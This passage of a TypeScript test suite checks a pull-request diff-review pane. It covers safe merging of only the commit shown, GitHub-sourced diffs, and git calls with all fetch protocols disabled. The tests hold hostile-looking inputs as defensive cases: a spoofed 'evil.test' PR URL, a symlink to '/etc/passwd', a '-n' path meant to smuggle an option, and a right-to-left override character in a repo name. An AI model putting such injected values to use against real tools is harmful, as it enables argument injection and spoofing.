  p.view.saveNote(p.cx);
  expect(p.view.notes.length).toBe(1);
  expect(review.noteMessage(p.view.notes[0], null).endsWith("z".repeat(2000))).toBe(true);
});

test("astrolabe-diff: the batch holds only whole notes that fit one message; the rest stay unsent", () => {
  const n = (i: number) => ({ path: `f${i}.ts`, line: i, side: "new", text: "y".repeat(2000) });
  const notes = [n(1), n(2), n(3), n(4), n(5)];
  const batch = review.fixBatch(notes, pr());
  expect(batch.length).toBe(3);
  expect(review.fixMessage(batch, pr()).length).toBeLessThanOrEqual(review.MAX_MESSAGE);
  expect(review.fixMessage(batch, pr()).endsWith("…")).toBe(false);
  expect(review.fixBatch([n(1)], pr()).length).toBe(1);
  expect(review.fixBatch([n(1), { ...n(2), text: "short" }], pr()).length).toBe(2);
});

const ghView = (state: Record<string, unknown>) => (cmd: string, args: string[]) => cmd === "gh" && args[1] === "view"
  ? { code: 0, stdout: JSON.stringify({ number: 212, title: "t", url: "https://github.com/me/app/pull/212", headRefName: "auth-fix", baseRefName: "main", headRefOid: SHA_B, baseRefOid: SHA_A, state: "OPEN", isDraft: false, mergeable: "MERGEABLE", statusCheckRollup: [{ status: "COMPLETED", conclusion: "SUCCESS" }], changedFiles: 1, additions: 1, deletions: 0, ...state }), stderr: "" }
  : undefined;
const merges = (calls: any) => calls.exec.filter((c: any[]) => c[0] === "gh" && c[2] === "merge");

test("astrolabe-diff: Merge takes two clicks, checks the PR again, and merges only the head shown", async () => {
  const ok = await pane({ exec: ghView({}) });
  showing(ok.view);
  ok.view.merge(ok.cx);
  await ok.settle();
  expect(ok.calls.exec).toEqual([]);
  ok.view.merge(ok.cx);
  await ok.settle();
  const gh = ok.calls.exec.filter((c) => c[0] === "gh");
  expect(gh[0].slice(0, 5)).toEqual(["gh", "pr", "view", "212", "-R"]);
  expect(gh[1]).toEqual(["gh", "pr", "merge", "212", "-R", "me/app", "--merge", "--match-head-commit", SHA_B]);

  // A push after the pane drew the PR, a new base, or red checks by the second click: no merge.
  for (const [state, why] of [[{ headRefOid: SHA_C }, /New commits/], [{ baseRefName: "release" }, /now targets release/], [{ statusCheckRollup: [{ status: "COMPLETED", conclusion: "FAILURE" }] }, /failing/]] as const) {
    const p = await pane({ exec: ghView(state) });
    showing(p.view);
    p.view.merge(p.cx); p.view.merge(p.cx);
    await p.settle();
    expect(merges(p.calls)).toEqual([]);
    expect(p.view.merges.error.says).toMatch(why);
  }
});

test("astrolabe-diff: a reload between the clicks disarms Merge; nothing merges a head that wasn't drawn", async () => {
  const p = await pane({ exec: ghView({ headRefOid: SHA_C }) });
  showing(p.view);
  p.view.merge(p.cx);
  // The poll drew the new head C between the clicks: the second click only arms again, on C.
  showing(p.view, pr({ headRefOid: SHA_C }));
  p.view.merge(p.cx);
  await p.settle();
  expect(merges(p.calls)).toEqual([]);
  expect(p.view.armed.pr.headOid).toBe(SHA_C);
  // The PR changed but its diff isn't drawn yet (loading), or only part of it is: Merge is off.
  for (const change of [{ shown: null }, { loading: true }, { cut: ["showing 1000 of 1200 files"] }, { mode: "commits" }]) {
    const q = await pane({ exec: ghView({}) });
    showing(q.view); Object.assign(q.view, change);
    q.view.merge(q.cx); q.view.merge(q.cx);
    await q.settle();
    expect(`${JSON.stringify(change)}: ${merges(q.calls).length}`).toBe(`${JSON.stringify(change)}: 0`);
    expect(q.view.mergeOff()).toBeTruthy();
  }
});

test("astrolabe-diff: Open on GitHub opens only the PR's own page", async () => {
  const p = await pane({});
  p.view.pr = pr();
  p.view.openOnGithub();
  p.view.pr = { ...pr(), url: "https://evil.test/pull/1" };
  p.view.openOnGithub();
  expect(p.calls.run).toEqual([["browser.open", { url: "https://github.com/me/app/pull/212", place: "right" }]]);
});

// git and gh answers for one repo at /repo on branch auth-fix with PR 212.
const GH_DIFF = "diff --git a/src/a.ts b/src/a.ts\nindex 1111111..2222222 100644\n--- a/src/a.ts\n+++ b/src/a.ts\n@@ -1,1 +1,2 @@\n x\n+y\n";
function repoExec(opts: { haveHead?: boolean; gh?: "ok" | "down" | "none"; promisor?: string; diff?: string; ghDiff?: string; branch?: string; shallow?: boolean; prState?: string } = {}) {
  return (cmd: string, args: string[]) => {
    if (cmd === "gh" && args[0] === "api") return opts.gh === "down" ? { code: 1, stdout: "", stderr: "error connecting to api.github.com" } : { code: 0, stdout: opts.ghDiff ?? GH_DIFF, stderr: "" };
    if (cmd === "gh") {
      if (opts.gh === "down") return { code: 1, stdout: "", stderr: "error connecting to api.github.com" };
      if (opts.gh === "none") return { code: 1, stdout: "", stderr: "no pull requests found for branch \"auth-fix\"" };
      if (args[0] === "pr" && args[1] === "merge") return { code: 0, stdout: "", stderr: "" };
      return ghView(opts.prState ? { state: opts.prState } : {})(cmd, args);
    }
    const a = args.filter((x) => !["--no-optional-locks", "--literal-pathspecs", "--no-replace-objects", "-c", "core.fsmonitor=false", "diff.autoRefreshIndex=false", "credential.helper="].includes(x) && !x.startsWith("protocol."));
    const out = (stdout: string, code = 0) => ({ code, stdout, stderr: "" });
    if (a[0] === "rev-parse" && a[1] === "--show-toplevel") return out("/repo\n");
    if (a[0] === "config") return opts.promisor ? out(opts.promisor) : out("", 1);
    if (a[0] === "branch") return out((opts.branch ?? "auth-fix") + "\n");
    if (a[0] === "rev-parse" && a.includes("HEAD")) return out(SHA_B + "\n");
    if (a[0] === "remote") return out("git@github.com:me/app.git\n");
    if (a[0] === "cat-file") return out("", opts.haveHead === false && a[2] === `${SHA_B}^{commit}` ? 1 : 0);
    if (a[0] === "merge-base") return opts.shallow && !a.includes("--is-ancestor") ? out("", 1) : out(SHA_A + "\n");
    if (a[0] === "log") return out(`${SHA_B}\0${SHA_A}\0Fix\n`);
    if (a[0] === "diff" && a[1] === "--numstat") return out("1\t0\tsrc/a.ts\0");
    if (a[0] === "diff") return out(opts.diff ?? "diff --git a/src/a.ts b/src/a.ts\n@@ -1,1 +1,2 @@\n x\n+y\n");
    return undefined;
  };
}

test("astrolabe-diff: a load reads the PR, draws its whole diff and saves the last look", async () => {
  const p = await pane({ exec: repoExec() });
  p.view.init({}, p.cx);
  await p.settle();
  expect(p.view.pr?.number).toBe(212);
  expect(p.view.files.map((f: any) => f.path)).toEqual(["src/a.ts"]);
  expect(p.view.rows.map((r: any) => r.kind)).toEqual(["@", " ", "+"]);
  expect(p.view.shown).toEqual({ repo: "me/app", number: 212, headOid: SHA_B, base: "main", baseOid: SHA_A });
  expect(p.view.mergeOff()).toBeNull();
  expect(p.sharedState["astrolabe-diff.looks"]).toEqual({ "astrolabe-diff.look:me/app:auth-fix": SHA_B });
  // Every git call after the first carries each protocol off, so no fetch can reach a remote.
  const gitCalls = p.calls.exec.filter((c) => c[0] === "git").map((c) => c.slice(1));
  expect(gitCalls[0]).toEqual(["rev-parse", "--show-toplevel"]);
  expect(gitCalls.length).toBeGreaterThan(5);
  for (const args of gitCalls.slice(1)) expect(args.slice(7, 7 + review.NO_FETCH.length)).toEqual(review.NO_FETCH);
  // Every diff names its paths literally, compares two commits and ends its options before them.
  for (const c of p.calls.exec.filter((c) => c[0] === "git" && c.includes("diff"))) {
    expect(c).toContain("--literal-pathspecs");
    expect(c.slice(c.indexOf("--end-of-options") + 1, c.indexOf("--end-of-options") + 3)).toEqual([SHA_A, SHA_B]);
  }
});

test("astrolabe-diff: a PR head that isn't here is never fetched: the whole PR is GitHub's, the local views say so", async () => {
  const p = await pane({ exec: repoExec({ haveHead: false }) });
  p.view.init({}, p.cx);
  await p.settle();
  expect(p.calls.exec.some((c) => c.includes("fetch"))).toBe(false);
  // The whole PR, which Merge acts on, needs no local commit.
  expect(p.view.files.map((f: any) => f.path)).toEqual(["src/a.ts"]);
  expect(p.view.shown?.headOid).toBe(SHA_B);
  p.view.setMode("commits", p.cx);
  await p.settle();
  expect(p.view.files).toEqual([]);
  expect(p.view.message).toMatch(/doesn't have PR 212's commits/);
  expect(p.view.mergeOff()).toMatch(/whole PR/);
});

test("astrolabe-diff: a branch named like a number never picks up the PR with that number", async () => {
  const p = await pane({ exec: repoExec({ branch: "212" }) });
  p.view.init({}, p.cx);
  await p.settle();
  // gh found PR 212, whose head is auth-fix: that isn't this branch's PR.
  expect(p.view.pr).toBeNull();
  expect(p.view.branch).toBe("212");
});

test("astrolabe-diff: a shallow checkout without the PR's merge base still draws the whole PR", async () => {
  const p = await pane({ exec: repoExec({ shallow: true }) });
  p.view.init({}, p.cx);
  await p.settle();
  expect(p.view.files.map((f: any) => f.path)).toEqual(["src/a.ts"]);
  expect(p.view.mergeOff()).toBeNull();
  p.view.setMode("commits", p.cx);
  await p.settle();
  expect(p.view.files).toEqual([]);
  expect(p.view.message).toMatch(/history under PR 212/);
});

test("astrolabe-diff: a branch whose base can't be found says so, never \"no commits\"", async () => {
  const exec = repoExec({ gh: "none" });
  const p = await pane({ exec: (cmd: string, args: string[]) => cmd === "git" && args.includes("--abbrev-ref") ? { code: 1, stdout: "", stderr: "" } : exec(cmd, args) });
  p.view.init({}, p.cx);
  await p.settle();
  expect(p.view.message).toMatch(/main branch to compare against/);
  expect(p.view.message).not.toMatch(/No commits/);
});

test("astrolabe-diff: a merge GitHub only queued isn't reported as merged", async () => {
  const p = await pane({ exec: repoExec() });
  p.view.init({}, p.cx);
  await p.settle();
  p.view.merge(p.cx); p.view.merge(p.cx);
  await p.settle();
  expect(merges(p.calls).length).toBe(1);
  expect(p.view.status).toMatch(/Merge requested for PR 212/);
});

test("astrolabe-diff: a refusal stops any load started before it from publishing", async () => {
  const p = await pane({ exec: repoExec() });
  const gen = p.view.gen, diffGen = p.view.diffGen;
  p.view.clear("Not a git repository");
  expect(p.view.gen).toBe(gen + 1);
  expect(p.view.diffGen).toBe(diffGen + 1);
});

test("astrolabe-diff: the whole PR is drawn from GitHub's compare of the exact base and head, never local objects", async () => {
  const p = await pane({ exec: repoExec({ diff: "diff --git a/src/a.ts b/src/a.ts\n@@ -1 +1 @@\n-x\n+LOCAL DECOY\n" }) });
  p.view.init({}, p.cx);
  await p.settle();
  expect(p.view.rows.map((r: any) => r.text)).toEqual(["@@ -1,1 +1,2 @@", "x", "y"]);
  const api = p.calls.exec.filter((c) => c[0] === "gh" && c[1] === "api");
  expect(api).toEqual([["gh", "api", "-H", "Accept: application/vnd.github.diff", `repos/me/app/compare/${SHA_A}...${SHA_B}`]]);
  // Read once per base and head: a poll at the same head doesn't ask again.
  p.view.load(p.cx);
  await p.settle();
  expect(p.calls.exec.filter((c) => c[0] === "gh" && c[1] === "api").length).toBe(1);
  // No local diff ran for the whole view.
  expect(p.calls.exec.some((c) => c[0] === "git" && c.includes("diff"))).toBe(false);
});

test("astrolabe-diff: every file of GitHub's diff must be drawable, and all files listed, or Merge stays off", async () => {
  const many = GH_DIFF + "diff --git a/b.bin b/b.bin\nindex 1..2 100644\n";
  const p = await pane({ exec: (cmd, args) => cmd === "gh" && args[1] === "view" ? ghView({ changedFiles: 2 })(cmd, args) : repoExec({ ghDiff: many })(cmd, args) });
  p.view.init({}, p.cx);
  await p.settle();
  expect(p.view.open).toBe("src/a.ts");
  expect(p.view.cut).toEqual(["b.bin: not shown"]);
  expect(p.view.mergeOff()).toMatch(/isn't shown/);
  const short = await pane({ exec: (cmd, args) => cmd === "gh" && args[1] === "view" ? ghView({ changedFiles: 3 })(cmd, args) : repoExec()(cmd, args) });
  short.view.init({}, short.cx);
  await short.settle();
  expect(short.view.cut).toEqual(["GitHub's diff lists 1 of 3 files"]);
  expect(short.view.mergeOff()).not.toBeNull();
  const down = await pane({ exec: repoExec({ gh: "ok" }) });
  down.view.githubDiff = async () => { throw new Error("GitHub's diff couldn't be read: HTTP 406"); };
  down.view.init({}, down.cx);
  await down.settle();
  expect(down.view.reads.error.details).toMatch(/HTTP 406/);
  expect(down.view.shown ?? null).toBeNull();
  expect(down.view.mergeOff()).not.toBeNull();
});

test("astrolabe-diff: GitHub not answering keeps the PR on screen; GitHub saying none drops it", async () => {
  let gh: "ok" | "down" | "none" = "ok";
  const base = repoExec();
  const p = await pane({ exec: (cmd, args) => (cmd === "gh" ? repoExec({ gh })(cmd, args) : base(cmd, args)) });
  p.view.init({}, p.cx);
  await p.settle();
  gh = "down";
  p.view.load(p.cx);
  await p.settle();
  expect(p.view.pr?.number).toBe(212);
  expect(p.view.status).toMatch(/Couldn't reach GitHub/);
  gh = "none";
  p.view.load(p.cx);
  await p.settle();
  expect(p.view.pr).toBeNull();
  expect(p.view.status).toBeNull();
});

test("astrolabe-diff: a pick's diff that lands after a mode change is dropped", async () => {
  let release: () => void = () => {};
  const gate = new Promise<void>((r) => { release = r; });
  const base = repoExec();
  const p = await pane({ exec: (cmd, args) => base(cmd, args) });
  p.view.init({}, p.cx);
  await p.settle();
  // A local view: the whole PR is GitHub's and needs no git per pick.
  p.view.setMode("since", p.cx);
  await p.settle();
  p.view.files.push({ path: "src/b.ts", add: 1, del: 0 });
  // b.ts's diff is slow: it lands after the mode change.
  const origGit = p.view.git.bind(p.view);
  p.view.git = async (args: string[]) => (args.includes("src/b.ts") ? (await gate, { code: 0, stdout: "@@ -1 +1 @@\n-STALE\n+STALE\n", stderr: "" }) : origGit(args));
  p.view.pick("src/b.ts", p.cx);
  p.view.setMode("commits", p.cx);
  // The mode change finishes first (its git answers at once), then b.ts's old diff lands.
  await new Promise((r) => setTimeout(r, 20));
  expect(p.view.mode).toBe("commits");
  release();
  await p.settle();
  expect(p.view.rows.some((r: any) => r.text === "STALE")).toBe(false);
  expect(p.view.mode).toBe("commits");
});

test("astrolabe-diff: notes show only in the range they were written in, and name its commit", async () => {
  const p = await pane({ exec: repoExec() });
  p.view.init({}, p.cx);
  await p.settle();
  const row = p.view.rows.find((r: any) => r.kind === "+");
  p.view.startNote(row, p.cx);
  p.view.input.value = () => "why?";
  p.view.saveNote(p.cx);
  expect(p.view.fileNotes().notes.length).toBe(1);
  expect(p.view.notes[0].at).toBe(SHA_B.slice(0, 12));
  p.view.setMode("commits", p.cx);
  await p.settle();
  p.view.range = { from: SHA_C, to: SHA_B };
  expect(p.view.fileNotes().notes.length).toBe(0);
});

test("astrolabe-diff: a click on a row opens a note on its line, and a click on lines since replaced does nothing", async () => {
  const p = await pane({ exec: repoExec() });
  p.view.init({}, p.cx);
  await p.settle();
  const i = p.view.rows.findIndex((r: any) => r.kind === "+"), gen = p.view.rowsGen;
  p.view.clickRow(`${gen}:${i}`, p.cx);
  expect(p.view.fileNotes().editing).toMatchObject({ line: p.view.rows[i].number, side: "new" });
  p.view.editing = null;
  p.view.clickRow(`${gen}:0`, p.cx); // the @@ row holds no line
  expect(p.view.editing).toBeNull();
  p.view.setLines(["@@ -1 +1 @@", "+x", "+y"]);
  p.view.clickRow(`${gen}:${i}`, p.cx);
  expect(p.view.editing).toBeNull();
});

// Every builder method render() calls is one gpui-kit declares, on every path: rows, notes, the
// editor, the commit stepper and the disabled buttons. (A real render runs in the app's own tests.)
for (const own of [true, false]) test(`astrolabe-diff: render calls only gpui-kit's declared builders, on every path (${own ? "the look" : "a plain theme"})`, async () => {
  const dts = await readFile(new URL("../../api/gpui-kit.d.ts", import.meta.url), "utf8");
  const declared = new Set([...dts.matchAll(/^\s+(\w+)\s*(?:<[^>(]*>)?\s*\(/gm)].map((m) => m[1]));
  const unknown = new Set<string>();
  let rowsDrawn = 0, inRows = false;
  const el = (): any => new Proxy(() => {}, {
    get: (_t, k) => {
      if (typeof k !== "string") return undefined;
      if (!declared.has(k)) unknown.add(k);
      // As the real list: a handler registered inside a row throws, and then no row draws at all.
      if (inRows && k.startsWith("on_")) throw new Error(`${k} inside a virtual list's row`);
      if (k === "when") return (c: unknown, f: (e: any) => any) => (c ? f(el()) : el());
      if (k === "hover") return (f: (s: any) => any) => (f(el()), el());
      return () => el();
    },
  });
  const p = await pane({ agents: [agent("t1", "p1", "tabA", "idle")], panes: [{ pane: "p1", branch: "auth-fix", cwd: "/repo" }] });
  const v = p.view;
  showing(v);
  const range = { from: SHA_A, to: SHA_B };
  Object.assign(v, {
    base: "main", mode: "commits", commits: [{ sha: SHA_C, parent: SHA_A, subject: "one" }, { sha: SHA_B, parent: SHA_C, subject: "two" }], commitIndex: 1, range,
    files: [{ path: "src/a.ts", add: 2, del: 1, binary: false }, { path: "logo.png", add: 0, del: 0, binary: true }, { path: "new.txt", add: 0, del: 0, fresh: true }], open: "src/a.ts",
    notes: [{ id: 1, path: "src/a.ts", line: 89, side: "new", text: "why?", sent: false, range: `${SHA_A}..${SHA_B}` }, { id: 2, path: "src/a.ts", line: 89, side: "old", text: "gone", sent: true, range: `${SHA_A}..${SHA_B}` }],
    editing: { path: "src/a.ts", line: 90, side: "new", range: `${SHA_A}..${SHA_B}` }, armed: { until: Date.now() + 5000, pr: v.shown }, status: "hello", cut: ["x"],
  });
  for (const n of v.notes) n.target = v.targetKey();
  v.setLines(["@@ -88,3 +88,4 @@ f()", " keep", "-old", "+new", "+more"]);
  // The view's state, drawn by a copy of the class whose builders are the strict ones.
  const strict = await strictPane(el, (count: number, render: any) => {
    inRows = true;
    try { rowsDrawn += render({ start: 0, end: count }).length; } finally { inRows = false; }
  }, own);
  Object.setPrototypeOf(v, strict);
  for (const width of [1000, 320]) { v.width = width; rowsDrawn = 0; v.render({ notify() {} }); } // the files beside the lines, then above
  expect([...unknown]).toEqual([]);
  // The list holds the diff's rows only; notes and the editor sit under it.
  expect(rowsDrawn).toBe(5);
});

async function strictPane(el: () => any, list: (count: number, render: any) => void, own = true) {
  const source = inlineTokens(await readFile(new URL("main.js", dir), "utf8"))
    .replace(/^import [^;]*;[^\n]*\n/gm, "").replace(/^export default class (\w+)/m, "class $1");
  const env: Record<string, unknown> = {
    View: class {}, div: el, v_flex: el, h_flex: el, Input: { new: el }, Scrollbar: { vertical: el },
    v_virtual_list: (_id: string, count: number, _sizes: unknown, key: (i: number) => string, render: (r: any) => any[]) => {
      for (let i = 0; i < count; i++) key(i);
      list(count, render);
      return el();
    },
    InputState: { new: () => ({}) },
    agents: () => [agent("t1", "p1", "tabA", "idle")], panes: () => [{ pane: "p1", branch: "auth-fix", cwd: "/repo" }], focused: () => ({ tab: "tabA" }),
    exec: async () => ({ code: 0 }), hc: async () => ({ code: 0 }), run: () => null,
    shared: () => null, setShared: () => null, theme: themed(own), settings: () => ({ font_size: 12 }),
    window: () => ({ active: true }), props: () => ({}),
    ...review,
  };
  Object.assign(env, await lookModule(env), await rowsModule(env));
  const Diff = new Function(...Object.keys(env), `${source}; return Diff;`)(...Object.values(env));
  return Diff.prototype;
}

test("astrolabe-diff: a mode switch the poll overtakes still ends; Merge isn't left on Loading", async () => {
  let release: () => void = () => {};
  const gate = new Promise<void>((r) => { release = r; });
  const base = repoExec();
  const p = await pane({ exec: base });
  p.view.init({}, p.cx);
  await p.settle();
  // The switch's numstat waits; meanwhile the poll loads and draws whole again.
  const real = p.view.ok.bind(p.view);
  let hold = true;
  p.view.ok = async (args: string[]) => { if (hold && args[0] === "diff") { hold = false; await gate; } return real(args); };
  p.view.setMode("commits", p.cx);
  expect(p.view.files).toEqual([]);
  p.view.setMode("whole", p.cx);
  release();
  await p.settle();
  expect(p.view.pending).toBe(0);
  expect(p.view.mode).toBe("whole");
  expect(p.view.mergeOff()).toBeNull();
  // A pick during a switch doesn't keep shown from being set.
  p.view.files.push({ path: "src/b.ts", add: 1, del: 0 });
  p.view.setMode("commits", p.cx);
  p.view.setMode("whole", p.cx);
  p.view.pick("src/b.ts", p.cx);
  await p.settle();
  expect(p.view.shown?.headOid).toBe(SHA_B);
});

// The pane's git arguments against real git, in a scratch repo: a branch with two commits, a
// .git/info/attributes that marks everything binary (never committed, so not in the change),
// and a log.showSignature setting. The diff still shows text, and nothing errors.
test("astrolabe-diff: the git arguments work against real git", async () => {
  const { mkdtempSync, writeFileSync, mkdirSync, rmSync } = await import("node:fs");
  const { tmpdir } = await import("node:os");
  const { join } = await import("node:path");
  const root = mkdtempSync(join(tmpdir(), "astrolabe-diff-"));
  const env = { ...process.env, GIT_CONFIG_GLOBAL: join(root, "no-global"), GIT_CONFIG_NOSYSTEM: "1", GIT_AUTHOR_NAME: "t", GIT_AUTHOR_EMAIL: "t@t", GIT_COMMITTER_NAME: "t", GIT_COMMITTER_EMAIL: "t@t" };
  const git = (args: string[]) => {
    const r = Bun.spawnSync(["git", ...args], { cwd: root, env });
    return { code: r.exitCode, stdout: r.stdout.toString(), stderr: r.stderr.toString() };
  };
  try {
    git(["init", "-q", "-b", "main"]);
    writeFileSync(join(root, "a.ts"), "one\n");
    git(["add", "."]); git(["commit", "-q", "-m", "base"]);
    git(["update-ref", "refs/remotes/origin/main", "HEAD"]);
    git(["checkout", "-q", "-b", "auth-fix"]);
    writeFileSync(join(root, "a.ts"), "one\ntwo\n"); git(["commit", "-qam", "first"]);
    mkdirSync(join(root, "-n"), { recursive: true }); writeFileSync(join(root, "-n", "x.ts"), "x\n");
    git(["add", "."]); git(["commit", "-q", "-m", "second"]);
    writeFileSync(join(root, ".git", "info", "attributes"), "* -diff\n");
    git(["config", "log.showSignature", "true"]);
    writeFileSync(join(root, "dirty.ts"), "not committed\n");
    const p = await pane({ props: { bare: true, folder: root }, exec: (cmd, args) => cmd === "gh" ? { code: 1, stdout: "", stderr: "no pull requests found" } : (cmd === "git" ? git(args) : undefined) });
    p.view.init({}, p.cx);
    await p.settle();
    expect(p.view.status ?? null).toBeNull();
    expect(p.view.pr).toBeNull();
    expect(p.view.base).toBe("main");
    // Committed work only: dirty.ts is not in the list. The attributes file makes numstat say
    // binary, but the patch is still drawn as text, so it hides nothing.
    expect(p.view.files.map((f: any) => [f.path, f.binary])).toEqual([["-n/x.ts", true], ["a.ts", true]]);
    expect(p.view.rows.map((r: any) => [r.kind, r.text])).toEqual([["", "new file mode 100644"], ["@", "@@ -0,0 +1 @@"], ["+", "x"]]);
    expect(p.view.commits.map((c: any) => c.subject)).toEqual(["first", "second"]);
    p.view.setMode("commits", p.cx);
    await p.settle();
    // Oldest first: "first" changed a.ts; the stepper's next is "second".
    expect(p.view.files.map((f: any) => f.path)).toEqual(["a.ts"]);
    expect(p.view.rows.map((r: any) => r.kind)).toEqual(["@", " ", "+"]);
    p.view.step(1, p.cx);
    await p.settle();
    expect(p.view.files.map((f: any) => f.path)).toEqual(["-n/x.ts"]);
  } finally {
    rmSync(root, { recursive: true, force: true });
  }
});

// The app's own render test draws every shipped mod right after init, before any load lands.
test("astrolabe-diff: a fresh pane renders before its first load", async () => {
  const p = await pane({ exec: () => new Promise(() => {}) });
  p.view.init({}, p.cx);
  expect(() => p.view.render(p.cx)).not.toThrow();
  expect(p.view.mergeOff()).toBeTruthy();
});

test("astrolabe-diff: git is told every protocol is off; partial clones are spotted; the repo leads the header", () => {
  const on = review.NO_FETCH.filter((x: string) => x !== "-c");
  expect(on).toEqual(["protocol.allow=never", ...["file", "git", "ssh", "http", "https", "ftp", "ftps", "ext", "fd"].map((p) => `protocol.${p}.allow=never`), "credential.helper="]);
  expect(review.NO_FETCH.filter((x: string) => x === "-c").length).toBe(on.length);
  const pc = /partial clone/, z = (...e: string[][]) => e.map(([sc, k, v]) => `${sc}\0${k}${v === undefined ? "" : `\n${v}`}\0`).join("");
  expect(review.configRefusal("")).toBeNull();
  expect(review.configRefusal(z(["local", "extensions.partialclone", "origin"]))).toMatch(pc);
  expect(review.configRefusal(z(["local", "remote.origin.promisor", "true"]))).toMatch(pc);
  expect(review.configRefusal(z(["local", "remote.origin.promisor"]))).toMatch(pc);
  // A promisor key refuses whatever its value: there's no reason for one in a checkout this reads.
  expect(review.configRefusal(z(["local", "remote.origin.promisor", "false"]))).toMatch(pc);
  // A remote name may hold spaces; -z keeps key and value apart.
  expect(review.configRefusal(z(["local", "remote.a b.vcs", "foo"]))).toMatch(/remote helper/);
  expect(review.configRefusal(z(["local", "remote.a b.promisor", "true"]))).toMatch(pc);
  expect(review.configRefusal(z(["local", "protocol.ftp.allow", "always"]))).toMatch(/allows a network protocol/);
  expect(review.configRefusal(z(["worktree", "protocol.foo.allow", "user"]))).toMatch(/allows a network protocol/);
  expect(review.configRefusal(z(["local", "protocol.ssh.allow", "never"], ["command", "protocol.allow", "never"]))).toBeNull();
  // The person's own settings are theirs: a global protocol.file.allow is fine.
  expect(review.configRefusal(z(["global", "protocol.file.allow", "always"]))).toBeNull();
  // An astral character in a quoted path, and the tab git puts after a path with a space.
  expect(review.unquotePath('"a\\"\u{1F600}"')).toBe('a"\u{1F600}');
  const spaced = review.parseUnified("diff --git a/my f.txt b/my f.txt\nindex 1..2 100644\n--- a/my f.txt\t\n+++ b/my f.txt\t\n@@ -1 +1 @@\n-x\n+y\n");
  expect(spaced.map((f: any) => f.path)).toEqual(["my f.txt"]);
  // A type change is two sections with one path: one entry, both drawn.
  const typed = review.parseUnified("diff --git a/x b/x\ndeleted file mode 100644\nindex 1..0\n--- a/x\n+++ /dev/null\n@@ -1 +0,0 @@\n-a\ndiff --git a/x b/x\nnew file mode 120000\nindex 0..2\n--- /dev/null\n+++ b/x\n@@ -0,0 +1 @@\n+/etc/passwd\n\\ No newline at end of file\n");
  expect(typed.map((f: any) => [f.path, f.add, f.del])).toEqual([["x", 1, 1]]);
  expect(typed[0].lines).toContain("+/etc/passwd");
  expect(typed[0].lines).toContain("new file mode 120000");
  // A hunk cut short (a diff truncated in transit) can't be drawn faithfully.
  expect(review.parseUnified("diff --git a/a b/a\n--- a/a\n+++ b/a\n@@ -1,3 +1,3 @@\n a\n-b\n")[0].lines).toEqual([]);
  expect(review.hunksWhole(["@@ -1,2 +1,2 @@", " a", "-b", "+c", "\\ No newline at end of file"])).toBe(true);
  expect(review.hunksWhole(["@@ -1 +1 @@", "-a", "+b", "+extra"])).toBe(false);
  expect(review.unquotePath('"caf\\303\\251 \\"x\\""')).toBe('café "x"');
  expect(review.unquotePath("plain")).toBe("plain");
  const parsed = review.parseUnified("diff --git a/s.sh b/s.sh\nold mode 100644\nnew mode 100755\nindex 1..2\n--- a/s.sh\n+++ b/s.sh\n@@ -1 +1 @@\n-a\n+b\n"
    + "diff --git a/gone.ts b/gone.ts\ndeleted file mode 100644\nindex 1..0\n--- a/gone.ts\n+++ /dev/null\n@@ -1 +0,0 @@\n-z\n"
    + "diff --git a/old name b/new name\nsimilarity index 100%\nrename from old name\nrename to new name\n"
    + 'diff --git "a/caf\\303\\251" "b/caf\\303\\251"\nnew file mode 100644\nindex 0..1\nBinary files /dev/null and "b/caf\\303\\251" differ\n');
  expect(parsed.map((f: any) => [f.path, f.add, f.del, f.binary])).toEqual([["s.sh", 1, 1, false], ["gone.ts", 0, 1, false], ["new name", 0, 0, false], ["café", 0, 0, true]]);
  // A mode change shows even when the file's content changed too.
  expect(parsed[0].lines).toEqual(["old mode 100644", "new mode 100755", "@@ -1 +1 @@", "-a", "+b"]);
  expect(parsed[2].lines).toEqual(["similarity index 100%", "rename from old name", "rename to new name"]);
  expect(review.headerLines(["diff --git a/x b/x", "old mode 100644", "new mode 100755"])).toEqual(["old mode 100644", "new mode 100755"]);
  expect(review.headerLines(["diff --git a/x b/x", "index 1..2"])).toEqual([]);
  expect(review.subtitle(pr(), "auth-fix", "main", "me/app")).toBe("me/app · auth-fix → main · checks green");
  // The top row cuts a long branch in the middle, so the one Merge goes into stays in sight.
  expect(["auth-fix", "a-branch-of-24-characters", null].map(review.shortBranch)).toEqual(["auth-fix", "a-branch-of-…-characters", null]);
  expect(review.subtitle(null, "auth-fix", "main", "me/a\u202epp")).toBe("me/a\\u{202e}pp · auth-fix → main · no PR yet");
});

test("astrolabe-diff: a partial clone is refused before any object is read", async () => {
  for (const promisor of ["local\0remote.origin.promisor\ntrue\0", "local\0extensions.partialclone\norigin\0"]) {
    const p = await pane({ exec: repoExec({ promisor }) });
    p.view.init({}, p.cx);
    await p.settle();
    expect(p.view.message).toMatch(/partial clone/);
    expect(p.view.pr ?? null).toBeNull();
    expect(p.view.files).toEqual([]);
    expect(p.view.mergeOff()).not.toBeNull();
    const subs = p.calls.exec.filter((c) => c[0] === "git").map((c) => c.slice(1).filter((x: string) => !x.startsWith("-") && !x.includes("="))[0]);
    expect(subs).toEqual(["rev-parse", "config"]);
  }
  const ok = await pane({ exec: repoExec({ promisor: "global\0protocol.file.allow\nalways\0" }) });
  ok.view.init({}, ok.cx);
  await ok.settle();
  expect(ok.view.pr?.number).toBe(212);
});

test("astrolabe-diff: a local view shows mode lines, hunks or not, and counts a file it can't draw as cut", async () => {
  const local = async (diff: string) => {
    const p = await pane({ exec: repoExec({ diff }) });
    p.view.init({}, p.cx);
    await p.settle();
    p.view.setMode("since", p.cx);
    await p.settle();
    return p;
  };
  const mode = await local("diff --git a/src/a.ts b/src/a.ts\nold mode 100644\nnew mode 100755\n");
  expect(mode.view.rows.map((r: any) => r.text)).toEqual(["old mode 100644", "new mode 100755"]);
  expect(mode.view.cut).toEqual([]);
  const both = await local("diff --git a/src/a.ts b/src/a.ts\nold mode 100644\nnew mode 100755\nindex 1..2\n--- a/src/a.ts\n+++ b/src/a.ts\n@@ -1 +1 @@\n-a\n+b\n");
  expect(both.view.rows.map((r: any) => r.text)).toEqual(["old mode 100644", "new mode 100755", "@@ -1 +1 @@", "a", "b"]);
  const blank = await local("diff --git a/src/a.ts b/src/a.ts\nindex 1111111..2222222\n");
  expect(blank.view.cut).toEqual(["src/a.ts: not shown"]);
});

test("astrolabe-diff: a read that fails says so with Try again, which asks GitHub at once, and a good read takes it down", async () => {
  let down = true;
  const p = await pane({ exec: (cmd, args) => cmd === "gh" && args[0] === "api" && down ? { code: 1, stdout: "", stderr: "HTTP 502" } : repoExec()(cmd, args) });
  p.view.init({}, p.cx);
  await p.settle();
